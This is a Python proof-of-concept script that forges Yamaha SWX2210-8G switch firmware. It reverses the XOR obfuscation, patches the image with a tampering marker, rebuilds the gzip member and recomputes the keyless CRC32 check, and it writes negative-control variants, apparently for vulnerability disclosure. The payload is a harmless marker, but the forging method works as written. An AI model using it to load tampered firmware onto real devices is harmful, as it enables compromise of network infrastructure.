#!/usr/bin/env python3
"""Build attacker-forged Yamaha SWX2210-8G firmware files from the vendor file (Python stdlib only).

Everything needed to make the device accept the result is public:
  * the 512-byte XOR keystream (embedded in the firmware at app.bin+0x9c9810, and equal to the
    ciphertext of the all-zero block of any vendor file, raw[0x200:0x400]),
  * the container layout (QT08 header, boot loader, gzip member, zlib CRC32 trailer),
  * the keyless CRC32 that is the only integrity check.

Usage: python3 -I forge.py <swx2210-8g.bin> <out_dir>
Writes (all XOR-obfuscated like the vendor file unless noted):
  forged.bin            payload patched, gzip member rebuilt with stock zlib, Rev.1.02.15.00,
                        CRC32 recomputed by the forger
  forged_stale_crc.bin  same container, but the vendor's CRC32 value kept (negative control)
  forged_old.bin        same payload with Rev.1.02.13.00 (older than the running image)
  forged_plain.bin      forged.bin without the XOR layer (the Web upload path takes this form too)
"""
import gzip
import hashlib
import struct
import sys
import zlib
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))      # -I: add the script's own directory
from unpack import deobfuscate                                   # noqa: E402

GZ_OFF = 0x7A28                                               # gzip member inside the QT08 container
MARK_CPR = b"Copyright (c) 2018-2025 Yamaha Corporation. All Rights Reserved.\n"
MARK_NEW = MARK_CPR.replace(b"Yamaha Corporation", b"TAMPERED-B05-27".ljust(len(b"Yamaha Corporation")))   # same length
BUILD = b"FORGED-B05-27 00:00:00"                              # same length as the vendor build stamp


def xor(data: bytes, ks: bytes) -> bytes:
    return bytes(b ^ ks[i % len(ks)] for i, b in enumerate(data))


def build(dec: bytes, version=(1, 2, 15, 0), trailer=None) -> bytes:
    """Return a plain (not XOR-obfuscated) QT08 container with a re-compressed, patched image."""
    app = bytearray(gzip.decompress(dec[GZ_OFF:len(dec) - 4]))
    assert app.count(MARK_CPR) == 1 and len(MARK_NEW) == len(MARK_CPR) and len(BUILD) <= 0x18
    o = app.index(MARK_CPR)
    app[o:o + len(MARK_CPR)] = MARK_NEW                      # 1) patch the application image
    struct.pack_into(">4H", app, 0x0C, *version)             #    (and its own QT08 header)
    app[0x18:0x30] = BUILD.ljust(0x18, b"\0")

    name_end = dec.index(b"\0", GZ_OFF + 10)                 # 2) gzip member: vendor header (FNAME),
    co = zlib.compressobj(9, zlib.DEFLATED, -15)             #       new deflate stream from stock zlib
    member = (dec[GZ_OFF:name_end + 1] + co.compress(bytes(app)) + co.flush()
              + struct.pack("<II", zlib.crc32(bytes(app)) & 0xFFFFFFFF, len(app)))

    head = bytearray(dec[:GZ_OFF])                           # 3) QT08 header + boot loader, re-stamped
    struct.pack_into(">4H", head, 0x0C, *version)
    head[0x18:0x30] = BUILD.ljust(0x18, b"\0")
    body = bytes(head) + member
    body = body[:0x60] + struct.pack("<I", len(body)) + body[0x64:]      # +0x60: length (file size - 4)

    crc = zlib.crc32(body) & 0xFFFFFFFF if trailer is None else trailer   # 4) keyless CRC32 trailer
    return body + struct.pack("<I", crc)


def main():
    src, out = Path(sys.argv[1]), Path(sys.argv[2])
    out.mkdir(parents=True, exist_ok=True)
    raw = src.read_bytes()
    ks, dec = raw[0x200:0x400], deobfuscate(raw)
    stale = struct.unpack("<I", dec[-4:])[0]
    for name, version, plain, trailer in (("forged.bin", (1, 2, 15, 0), False, None),
                                           ("forged_stale_crc.bin", (1, 2, 15, 0), False, stale),
                                           ("forged_old.bin", (1, 2, 13, 0), False, None),
                                           ("forged_plain.bin", (1, 2, 15, 0), True, None)):
        cont = build(dec, version, trailer)
        data = cont if plain else xor(cont, ks)
        (out / name).write_bytes(data)
        ok = zlib.crc32(cont[:-4]) & 0xFFFFFFFF == struct.unpack("<I", cont[-4:])[0]
        print(f"{name:22s} {len(data):8d} bytes  sha256={hashlib.sha256(data).hexdigest()}  "
              f"Rev.{version[0]:02d}.{version[1]:02d}.{version[2]:02d}  "
              f"trailer {'recomputed' if ok else 'vendor value (stale)'}  "
              f"{'plain' if plain else 'xor-obfuscated'}")


if __name__ == "__main__":
    main()
